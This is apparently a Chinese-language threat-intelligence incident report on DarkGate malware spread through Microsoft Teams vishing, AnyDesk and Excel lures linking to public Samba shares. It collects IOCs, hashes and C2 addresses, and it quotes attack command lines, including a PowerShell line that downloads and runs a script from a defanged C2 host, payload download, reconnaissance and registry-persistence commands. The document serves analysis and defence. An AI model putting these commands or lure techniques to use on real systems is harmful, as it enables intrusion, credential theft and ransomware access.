# [事件] DarkGate经Microsoft_Teams外部私聊与Excel启用编辑AutoIt远控链

* **攻击类型**：高危权限诱导（邮件轰炸配合 Teams 语音冒充技术支持/合作方诱装远控、Excel 模板外链公开 Samba 共享脚本执行及 AutoIt/AutoHotKey 内存加载）
* **活跃时间与地区**：2023 年 8 月 Qakbot 基础设施瓦解后激增，2024 年 3 月至 4 月集中爆发 Excel-Samba 波次（2024 年 4 月 9 日单日记录约 2,000 个样本，以北美为主并扩散至欧洲与亚洲部分地区），2024 年 11–12 月至 2025 年 10 月持续观测到经 Microsoft Teams 语音/外部私聊投递 DarkGate 及关联勒索生态（如 `Storm-1674`、`Sangria Tempest`）
* **涉事软件与样本**：
  * **恶意家族与投递工具集**：`DarkGate`（2018 年首次记录，由 `RastaFarEye` 在 `Exploit.IN` 与 `XSS.is` 以 MaaS 运营，2023 年 10 月发布 v5、2024 年 1 月演进至 v6.1.6；检出名 `Trojan.Win64.DARKGATE.A`、`Trojan.Win32.DARKGATE.E`、`Trojan.AutoIt.DARKGATE.D`、`Trojan.VBS.DARKGATE.B`）、开源红队投递工具 `TeamsPhisher`、`AADInternals`、`TeamFiltration`、`TeamsEnum`、`MSFT-Recon-RS`、`GraphRunner`、`ConvoC2`
  * **滥用远程支持与办公/运行时软件**：`Microsoft Teams`、`Microsoft Remote Support`（Microsoft Store 安装失败后切换）、`AnyDesk`（`AnyDesk.exe --local-service`）、`Microsoft Excel`（`.xlsx`）、`Autoit3.exe`、合法 `AutoHotKey.exe`（SHA-256：`897b0d0e64cf87ac7086241c86f757f3c94d6826f949a1f0fec9c40892c0cecb`）、`rundll32.exe`、`certutil.exe`
  * **被劫持/伪造的宿主进程**：`MicrosoftEdgeUpdateCore.exe`（`C:\Program Files (x86)\Microsoft\EdgeUpdate\1.3.195.35\MicrosoftEdgeUpdateCore.exe`）
  * **C2、SMB 共享与载荷 URL**：
    * 2024 年 12 月 Trend Micro 披露 Teams 语音钓鱼案 C2：`179.60.149[.]194`（80 端口 C2、8080 端口分发 `hxxp://179[.]60[.]149[.]194:8080/fdgjsdmt` 与 `dogjaafa`）
    * 2024 年 3–4 月 Unit 42 披露公开 Samba 共享与下载域名：`file:///\\167.99.115[.]33\share\EXCEL_OPEN_DOCUMENT.vbs`、`file:///\\5.180.24[.]155\azure\EXCEL_DOCUMENT_OPEN.JS..........`、`adfhjadfbjadbfjkhad44jka[.]com`（`/aa`、`/xxhhodrq`、`/zanmjtvh`）、`nextroundst[.]com`（`/aa`、`/ffcxlohx`、`/nlcsphze`）、`diveupdown[.]com`（`/aa`、`/aaa`、`/hlsxaifp`、`/yhmrmmgc`）；C2 服务器 `updateleft.com`、`wear626.com`、`78.142.18[.]222`
  * **已核验样本哈希（SHA-256）**：
    * 2024 年 12 月 Teams 语音钓鱼波次：`SafeStore.dll`（原名 `epaas_client.dll`，`1cbda9a3f202e7aacc57bcf3d43ec7b1ca42564a947d6b5a778df90cddef079a`）、`SystemCert.exe`（`4e291266399bd8db27da0f0913c041134657f3b1cf45f340263444c050ed3ee1`）、`StaticSrv.exe`（`faa54f7152775fa6ccaecc2fe4a6696e5b984dfa41db9a622e4d3e0f59c82d8b`）、`script.a3x`（`bb56354cdb241de0051b7bcc7e68099e19cc2f26256af66fad69e3d2bc8a8922`）、`spamfilter_v1.4331.vbs`（`e4d13af4bfc3effe4f515c2530b1b182e18ad0c0a3dacac4dd80d6edcf0b007a`）
    * 2024 年 3–4 月 Excel-Samba 波次 `.xlsx` 诱饵：`378b000edf3bfe114e1b7ba8045371080a256825f25faaea364cf57fa6d898d7`、`ba8f84fdc1678e133ad265e357e99dba7031872371d444e84d6a47a022914de9`、`a01672db8b14a2018f760258cf3ba80cda6a19febbff8db29555f46592aedea6`、`02acf78048776cd52064a0adf3f7a061afb7418b3da21b793960de8a258faf29`、`2384abde79fae57568039ae33014184626a54409e38dee3cfb97c58c7f159e32`、`4b45b01bedd0140ced78e879d1c9081cecc4dd124dcf10ffcd3e015454501503`、`08d606e87da9ec45d257fcfc1b5ea169b582d79376626672813b964574709cba`、`585e52757fe9d54a97ec67f4b2d82d81a547ec1bd402d609749ba10a24c9af53`、`51f1d5d41e5f5f17084d390e026551bc4e9a001aeb04995aff1c3a8dbf2d2ff3`、`44a54797ca1ee9c896ce95d78b24d6b710c2d4bcb6f0bcdc80cd79ab95f1f096`、`b28473a7e5281f63fd25b3cb75f4e3346112af6ae5de44e978d6cf2aac1538c1`
    * 2024 年 3–4 月 `.js`/`.vbs` 载荷：`96e22fa78d6f5124722fe20850c63e9d1c1f38c658146715b4fb071112c7db13`、`f9d8b85fac10f088ebbccb7fe49274a263ca120486bceab6e6009ea072cb99c0`、`2e34908f60502ead6ad08af1554c305b88741d09e36b2c24d85fd9bac4a11d2f`
    * 2024 年 3–4 月 PowerShell 载荷：`9b2be97c2950391d9c16497d4362e0feb5e88bfe4994f6d31b4fda7769b1c780`、`9a2a855b4ce30678d06a97f7e9f4edbd607f286d2a6ea1dde0a1c55a4512bb29`、`51ab25a9a403547ec6ac5c095d904d6bc91856557049b5739457367d17e831a7`、`b4156c2cd85285a2cb12dd208fcecb5d88820816b6371501e53cb47b4fe376fd`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：地下 MaaS 武器化、Teams 租户侦察与邮件轰炸前置施压

* **行为序列与强迫交互**：
  1. **MaaS 版本迭代与生态协同**：DarkGate 由开发者 `RastaFarEye` 在 `Exploit.IN` 与 `XSS.is` 论坛以高价租用模式（v5 公布售价 2.5 万美元/月、限时 2 万美元/月）持续更新免杀、单 DLL 签名构建器与加密协议；2023 年 8 月后，包括勒索访问代理 `Storm-1674` 与 `Sangria Tempest` 在内的团伙利用 `TeamsPhisher` 等工具经 Microsoft Teams 投递 DarkGate。
  2. **外部租户枚举与身份伪装**：攻击者借助 `TeamsEnum`、`TeamFiltration`、`ROADtools`、`MSFT-Recon-RS` 等工具查询 Microsoft Graph API，探测未关闭外部通信或隐私模式的企业租户与员工在线状态（Presence），或收购/入侵合法企业租户并在群聊/私聊中将显示名伪装为 `"Help Desk"`、`"IT Support"` 或已知外部供应商（如 2024 年末 `VEILdrive` 行动）。
  3. **邮件轰炸制造紧急心理压迫（Teams 语音钓鱼波次）**：在 Trend Micro 2024 年 12 月披露的真实事件中，女性受害者先是短时间内收到数千封垃圾邮件（Email Bombing），在收件箱瘫痪与焦虑状态下，随即接到来自 Microsoft Teams 的语音通话。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 在 Microsoft Teams 语音钓鱼事件中，受害者先遭到数千封垃圾邮件轰炸，随后在 Teams 通话中接到自称某已知外部客户/供应商员工的来电，对方以协助处理或配合业务操作为由，先要求其通过 Microsoft Store 安装 `Microsoft Remote Support` 应用；安装失败后，随即改口引导其通过浏览器访问官网下载 `AnyDesk` 并输入自身凭据交出远控权。
> * 在 Microsoft 披露的跨租户 Teams 社工行动中，外部冒充账号常将显示名设为 `"Microsoft Security"`、`"Help Desk"`、`"Help Desk Team"`、`"Help Desk IT"` 或 `"office"` 等，以 IT 支持排查垃圾邮件、安全验证或远程协助为借口发起一对一聊天与语音/视频通话。

![阶段 1 实景（报告原图）：DarkGate开发者RastaFarEye于Exploit.IN论坛发布v5更新公告（涵盖AU3免杀重构、签名可执行单DLL构建及2.5万美元/月租用定价）](../../assets/report_screenshots/p1_perm/unit42-paloaltonetworks--6bb46e39bb_1f3ab0c1.png)

#### 阶段 2：Teams 诱导安装远控工具 / Excel 模板超链接外链公开 Samba

* **行为序列与强迫交互**：
  1. **路径 A（Teams 语音钓鱼诱装 `AnyDesk`）**：受害者在 Teams 通话引导下尝试从 Microsoft Store 安装 `Microsoft Remote Support` 失败后，按攻击者口头指示通过浏览器下载官方 `AnyDesk.exe` 并运行，几秒后程序以 `"C:\Users\<user>\Downloads\AnyDesk.exe" --local-service` 参数启动为本地服务，向攻击者开放高权限或隐蔽的远程桌面操作通道，并诱导受害者在弹窗中输入凭据。
  2. **路径 B（Teams 投递 / 钓鱼投递 `.xlsx` 诱饵与公开 Samba 共享）**：在 2024 年 3–4 月波次中，攻击者发送仿冒正式财税/业务单据命名的 Excel 文件（如 `paper<NUM>-<DD>-march-2024.xlsx`、`march-D<NUM>-2024.xlsx`、`ACH-<NUM>-<DD>March.xlsx`、`attach#<NUM>-<DATE>.xlsx`、`01 CT John Doe.xlsx`、`april2024-<NUM>.xlsx`、`statapril2024-<NUM>.xlsx`），工作表打开后呈现云端文件提示模板与醒目的 `[Open]` 按钮，按钮底层在 `drawing.xml.rels` 中嵌入指向公开 Samba 共享的 `file://` URL（如 `file:///\\167.99.115[.]33\share\EXCEL_OPEN_DOCUMENT.vbs` 或假借 `azure` 共享名的 `file:///\\5.180.24[.]155\azure\EXCEL_DOCUMENT_OPEN.JS..........`）。
  3. **路径 C（ClickFix 式 HTML 剪贴板粘贴诱导）**：Unit 42 同时梳理了自 2023 年 8 月以来的并行手法，包括利用 `.html` 页面诱导用户复制恶意脚本并粘贴到 Windows「运行（Run）」对话框执行以感染 DarkGate。
* **真实诱骗原话 / 界面文案**：

> **【Excel 诱饵工作表界面按钮文案（Unit 42 披露图 4 模板）】**
> * `"Open"`（打开）
>
> **【正式业务单据伪装命名样例】**
> * `paper<NUM>-<DD>-march-2024.xlsx` / `ACH-<NUM>-<DD>March.xlsx` / `01 CT John Doe.xlsx` / `statapril2024-<NUM>.xlsx`

#### 阶段 3：远控直投 / `rundll32` 假登录框混淆与 `AutoIt` / `AutoHotKey` 内存加载

* **行为序列与强迫交互**：
  1. **Teams+AnyDesk 路径：`SafeStore.dll` 假登录框掩护后台侦察与 `script.a3x` 注入**：
     * 攻击者通过已接管的 `AnyDesk` 会话向主机投放 `SafeStore.dll`（原名 `epaas_client.dll`）并由 `cmd.exe` 调用 `rundll32.exe SafeStore.dll,epaas_request_clone` 执行，界面弹出欺骗性**登录凭据表单（Login form）**转移受害者注意力；
     * 无论用户是否在该表单中输入凭据，后台均已同步执行 `cmd /c systeminfo`、`cmd /c route print`、`cmd /c ipconfig /all` 并将网络路由、网卡与系统配置写入 `123.txt`；
     * 随后 `AnyDesk` 投放的 `SystemCert.exe` 在 `C:\Temp\test\` 释放合法 `Autoit3.exe` 与加密载荷 `script.a3x`，执行 `c:\temp\test\AutoIt3.exe c:\temp\test\script.a3x`；`script.a3x` 在内存中解密为 Shellcode 并注入合法系统更新进程 `C:\Program Files (x86)\Microsoft\EdgeUpdate\1.3.195.35\MicrosoftEdgeUpdateCore.exe`，进而连接 `179.60.149[.]194:80` 并运行 `wmic ComputerSystem get domain > C:\ProgramData\fcdcdfc\kcbbbbc` 侦察域环境；
     * 数分钟后通过 `cscript spamfilter_v1.4331.vbs` 调用 PowerShell 从 `hxxp://179.60.149[.]194:8080/fdgjsdmt` 拉取脚本并下载 `dogjaafa` 保存为 `C:/rbne/dxqu/file.zip` 解压执行，再由 `StaticSrv.exe` 重复拉起 `AutoIt3.exe script.a3x`。
  2. **Excel-Samba 路径：PowerShell 杀软检测、`certutil` 解码与 50KB 注释膨胀脚本**：
     * 用户点击 `[Open]` 后拉取含大量打印机驱动垃圾代码的 `.vbs`（`EXCEL_OPEN_DOCUMENT.vbs`）或 `.js`（`11042024_1545_EXCEL_DOCUMENT_OPEN.js`），启动二阶段 PowerShell；
     * PowerShell 检查 `C:/ProgramData/Kaspersky Lab` 是否存在以规避卡巴斯基检测：若不存在，则下载 `AutoHotKey.exe` 的 ASCII 十六进制文本 `a.bin` 并借助 `certutil.exe -decodehex` 解码为可执行文件，配合含超过 50 KB 随机英文单词注释（有效代码仅 13 行）的 `script.ahk` 在内存中解密执行 `test.txt`。
  3. **多维度沙箱逃逸与注册表/启动项持久化**：DarkGate 内存载荷检查 CPU 标识、枚举 25+ 款杀软目录/进程及 `Vmtoolsd.exe` / `X32dbg.exe` / `Ida.exe` / `ProcessHacker.exe` 等分析工具；在 Teams 语音钓鱼案例中，被注入的 `MicrosoftEdgeUpdateCore.exe` 创建注册表持久化项 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\ddadcae`（指向 `"C:\ProgramData\fcdcdfc\Autoit3.exe" C:\ProgramData\fcdcdfc\bbbckdb.a3x`），并在 `C:\ProgramData\fcdcdfc\gdhfdfd\18-11-2024.log` 写入加密键盘日志。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * `SafeStore.dll`（原名 `epaas_client.dll`）通过 `rundll32.exe` 导出函数 `epaas_request_clone` 执行后，在前台弹出诱导输入凭据的伪造登录框（Login form），以此掩护后台静默运行的系统信息收集命令与 `AutoIt` 加载链（即使受害者未提交凭据，后台侦察仍照常完成）。

#### 阶段 4：加密 C2 回传、企业会话接管与勒索协同变现

* **行为序列与强迫交互**：
  1. **Base64 混淆 HTTP POST 外泄**：在 Unit 42 2024 年 3 月 14 日的实测感染中，DarkGate 通过明文 HTTP POST 请求（载荷经 Base64 编码及内部混淆算法加密）向 C2 外泄主机数据，单次观测 5 个请求累计传出约 `218 KB`。
  2. **持续侦察、窃密与向勒索软件导流**：在 Trend Micro 披露的 Teams 语音钓鱼案例中，Trend Micro MDR 团队在数据外泄前及时阻断并清除了驻留载荷；而在 Microsoft 追踪的更广泛 Teams 威胁生态中，与勒索软件关联的访问代理（如 `Storm-1674`、`Sangria Tempest`）将 DarkGate、`JSSloader` 及合法 RMM 工具作为初始立足点，配合 `AADInternals`、`GraphRunner` 窃取 Teams 聊天记录、OneDrive/SharePoint 文件或实施设备代码/MFA 劫持，最终服务于企业勒索与敲诈勒索。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段话术（Trend Micro 2024 年 12 月案例在数据外泄前已被 MDR 阻断）。

---


![阶段 1 实景（报告原图）：2023年8-9月DarkGate攻击活动全球地域分布（美洲41%、亚太中东非洲31%、欧洲28%）](../../assets/report_screenshots/p1_perm/www-trendmicro-com-626c87a05c_d9f87fd8.png)

![阶段 1 实景（报告原图）：Skype被入侵合作方账号聊天窗口实拍，投递带长空格伪装PDF的VBS附件NewAgreementsOperationSystem.pdf          www.skype.vbs并催促查收](../../assets/report_screenshots/p1_perm/www-trendmicro-com-626c87a05c_0786d6ea.png)

![阶段 3 实景（报告原图）：Trend Micro披露的DarkGate通过Skype投递VBS、复制curl.exe下载AutoIt3.exe与.au3脚本并内存注入完整感染链](../../assets/report_screenshots/p1_perm/www-trendmicro-com-626c87a05c_052c5f48.png)

### 真实样本静态逆向与代码对抗特征

* **Teams 语音钓鱼波次关键命令行序列（Trend Micro Vision One RCA 实录）**：
  ```cmd
  "C:\Users\<user>\Downloads\AnyDesk.exe" --local-service
  "C:\Windows\System32\cmd.exe" -> rundll32.exe SafeStore.dll,epaas_request_clone
  cmd /c systeminfo
  cmd /c route print
  cmd /c ipconfig /all
  c:\temp\test\AutoIt3.exe c:\temp\test\script.a3x
  "c:\windows\system32\cmd.exe" /c wmic ComputerSystem get domain > C:\ProgramData\fcdcdfc\kcbbbbc
  cscript spamfilter_v1.4331.vbs
  "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -Command Invoke-Expression (Invoke-RestMethod -Uri hxxp://179.60.149[.]194:8080/fdgjsdmt)
  ni 'C:/rbne/dxqu/' -Type Directory -Force;cd 'C:/rbne/dxqu/';Invoke-WebRequest -Uri "hxxp://179.60.149[.]194:8080/dogjaafa" -OutFile 'file.zip';Expand-Archive -Path 'file.zip' -DestinationPath 'C:/rbne/dxqu/';
  ```
* **注册表持久化与加密日志路径（Trend Micro 披露）**：
  * 注册表键值：`HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` -> 值名 `ddadcae`，数据 `"C:\ProgramData\fcdcdfc\Autoit3.exe" C:\ProgramData\fcdcdfc\bbbckdb.a3x`
  * 落盘副本与日志：`C:\ProgramData\fcdcdfc\Autoit3.exe`、`C:\ProgramData\fcdcdfc\bbbckdb.a3x`、`C:\ProgramData\fcdcdfc\gdhfdfd\18-11-2024.log`（加密击键日志）、`C:\Users\<user>\AppData\Roaming\EaDeKFb`
* **Excel-Samba 波次配置解密与反分析特征（Unit 42 逆向）**：
  * **双层配置混淆**：同一 `campaign_id`（如 `admin888`、`tompang`）甚至同一 C2 IP（`78.142.18[.]222`）的样本会更换不同的 8 位硬编码 `xor_key`（如 `SbCjRKFB`、`TNduHZgm`、`ClUqWMEv`、`VzJaSPos`）以对抗静态配置提取器。
  * **环境与反沙箱进程枚举**：检测 CPU 特征、`C:\ProgramData\Kaspersky Lab` 等 25+ 款安全软件路径/进程（含 `SentinelOne`、`Windows Defender`、`ESET`、`Bitdefender`、`Malwarebytes` 等），以及 `Vm3dservice.exe`、`Vmtoolsd.exe`、`X32dbg.exe`、`Ida.exe`、`ProcessHacker.exe` 等虚拟机与调试分析进程。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Palo Alto Unit 42: DarkGate Excel Lure to Public Samba Infection Chain (2024-07-10)](https://unit42.paloaltonetworks.com/ja/darkgate-malware-uses-excel-files)
  * [Trend Micro: Vishing via Microsoft Teams Facilitates DarkGate Intrusion (2024-12-13)](https://www.trendmicro.com/en/research/24/l/darkgate-malware.html)
  * [Microsoft Security Blog: Disrupting Threats Targeting Microsoft Teams (2025-10-07)](https://www.microsoft.com/en-us/security/blog/2025/10/07/disrupting-threats-targeting-microsoft-teams)
* [Trend Micro: DarkGate Opens Organizations via Skype & Teams](https://www.trendmicro.com/en_us/research/23/j/darkgate-opens-organizations-for-attack-via-skype-teams.html)
